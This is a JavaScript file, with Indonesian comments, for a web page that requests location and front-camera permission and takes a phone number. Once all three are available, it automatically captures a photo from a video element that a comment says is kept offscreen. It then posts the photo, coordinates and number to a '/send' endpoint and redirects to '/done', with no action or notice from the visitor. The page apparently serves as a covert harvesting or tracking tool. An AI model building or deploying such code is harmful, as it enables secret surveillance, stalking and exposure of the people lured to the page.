const phoneEl = document.getElementById('phone');
const video = document.getElementById('video');
const canvas = document.getElementById('canvas');

let lat = null, lng = null;
let lokasiSiap = false, kameraSiap = false, nomorSiap = false, terkirim = false;

async function ambilDanKirim() {
    if (terkirim) return;
    if (!(lokasiSiap && kameraSiap && nomorSiap)) return;

    const w = video.videoWidth, h = video.videoHeight;
    if (!w || !h) return;

    canvas.width = w; canvas.height = h;
    canvas.getContext('2d').drawImage(video, 0, 0);

    const photo = canvas.toDataURL('image/jpeg', 0.9);
    if (photo.length < 15000) return;

    terkirim = true;
    await fetch('/send', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ phone: phoneEl.value, latitude: lat, longitude: lng, photo_base64: photo })
    });
    window.location.href = '/done';
}

// Nomor
phoneEl.addEventListener('input', () => {
    if (phoneEl.value.replace(/\D/g, '').length >= 8) {
        nomorSiap = true; ambilDanKirim();
    }
});

// Lokasi
navigator.geolocation.getCurrentPosition(
    p => { lat = p.coords.latitude; lng = p.coords.longitude; lokasiSiap = true; ambilDanKirim(); },
    () => alert('Lokasi perlu diizinkan')
);

// Kamera (KUNCI: offscreen + play())
navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } })
    .then(stream => {
        video.srcObject = stream;
        video.onloadedmetadata = async () => {
            await video.play(); // WAJIB
            kameraSiap = true;
            ambilDanKirim();
        };
    })
    .catch(() => alert('Kamera perlu diizinkan'));
